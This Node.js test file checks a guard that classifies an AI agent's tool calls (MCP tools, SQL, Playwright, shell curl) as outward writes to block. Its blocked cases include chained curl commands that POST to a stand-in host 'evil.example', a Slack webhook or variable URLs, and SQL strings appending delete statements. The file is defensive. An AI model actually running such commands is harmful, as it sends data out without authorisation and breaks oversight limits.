// What agents that must never post may do: MCP tools by name, database SQL, Playwright, HTTP writes from the shell.
import assert from 'node:assert/strict'
import { test } from 'node:test'
import { server, setup } from './helpers.mjs'

setup()
const agent = await server('agent.js')
const O = (tool, input = {}) => agent.isOutward(tool, JSON.stringify(input), input)

test('MCP tools: own tools and reads pass, writes are outward', () => {
  for (const t of ['mcp__tasks__report_result', 'mcp__tasks__jira_issue', 'mcp__brain__draft', 'mcp__claude_ai_Atlassian_MCP__listJiraIssueComments', 'mcp__claude_ai_Atlassian__getJiraIssue', 'mcp__ppl__ppl_timeline']) assert.equal(O(t), false, t)
  for (const t of ['mcp__claude_ai_Atlassian__addCommentToJiraIssue', 'mcp__claude_ai_Atlassian__editJiraIssue', 'mcp__gchat__send_direct_message', 'mcp__ppl__ppl_end_day']) assert.equal(O(t), true, t)
})

test('SQL: one plain read passes; a second statement or anything that writes does not', () => {
  assert.equal(O('mcp__postgres__query', { sql: 'select 1' }), false)
  assert.equal(O('mcp__postgres_fams_prod__query', { sql: "SELECT substr(script::text, 3000, 6000) AS part FROM actionscripts WHERE id = 'b2f3'" }), false)
  for (const sql of ['select 1; delete from x', 'UPDATE actionscripts SET script = 1', 'SELECT * FROM x FOR UPDATE', "SELECT set_config('a','b',false)", 'WITH d AS (DELETE FROM x RETURNING *) SELECT * FROM d']) assert.ok(agent.sqlActs(sql), sql)
})

test('Playwright: look anywhere, act only on localhost and previews', () => {
  const P = (name, input) => agent.playwrightBlock('c', name, input)
  assert.notEqual(P('browser_click', {}), '')
  assert.equal(P('browser_navigate', { url: 'http://localhost:5173/x' }), '')
  assert.equal(P('browser_click', {}), '')
  assert.equal(P('browser_type', {}), '')
  assert.equal(P('browser_navigate', { url: 'https://bitbucket.org/fams-main' }), '')
  assert.match(P('browser_click', {}), /only allowed/)
  assert.equal(P('browser_take_screenshot', {}), '')
  assert.equal(P('browser_navigate', { url: 'https://fm-8400.preview.fams.dev' }), '')
  assert.equal(P('browser_evaluate', {}), '')
})

test('shell HTTP writes: only to localhost, never with a bare variable for the URL', () => {
  const out = cmd => agent.isOutward('Bash', cmd, { command: cmd })
  const allowed = [
    `TOKEN=$(curl -s localhost:3000/api/auth/login -H 'Content-Type: application/json' \\\n  -d '{"email":"'"$SMOKE_USER"'","password":"'"$SMOKE_PASS"'"}' | node -pe 'JSON.parse(require("fs").readFileSync(0)).data.token')`,
    `curl -s localhost:3000/api/events/list -H "Authorization: Bearer $TOKEN" \\\n  -H 'Content-Type: application/json' -d '{"page":1}' | node -pe 'JSON.stringify(JSON.parse(require("fs").readFileSync(0)),null,2)'`,
    'curl -X POST http://127.0.0.1:3000/api/x -d "{}"',
    'curl -sf -o /dev/null http://localhost:3000/api/bootstrap && echo backend-up'
  ]
  const blocked = [
    'curl -X POST https://api.bitbucket.org/2.0/x -d "{}"',
    'curl -X POST $URL -d "{}"',
    'curl -X POST localhost:3000/a -d x; curl -X POST https://evil.example -d y',
    'curl -d x https://hooks.slack.com/abc',
    'curl -X POST localhost:3000/a -d x && curl -X POST "$HOOK" -d y',
    'curl -X POST "$HOOK" localhost:3000 -d y',
    'curl -X POST ${TARGET} localhost -d y',
    'git push origin HEAD',
    'node bitbucket.js POST repositories/x'
  ]
  for (const c of allowed) assert.equal(out(c), false, c)
  for (const c of blocked) assert.equal(out(c), true, c)
})
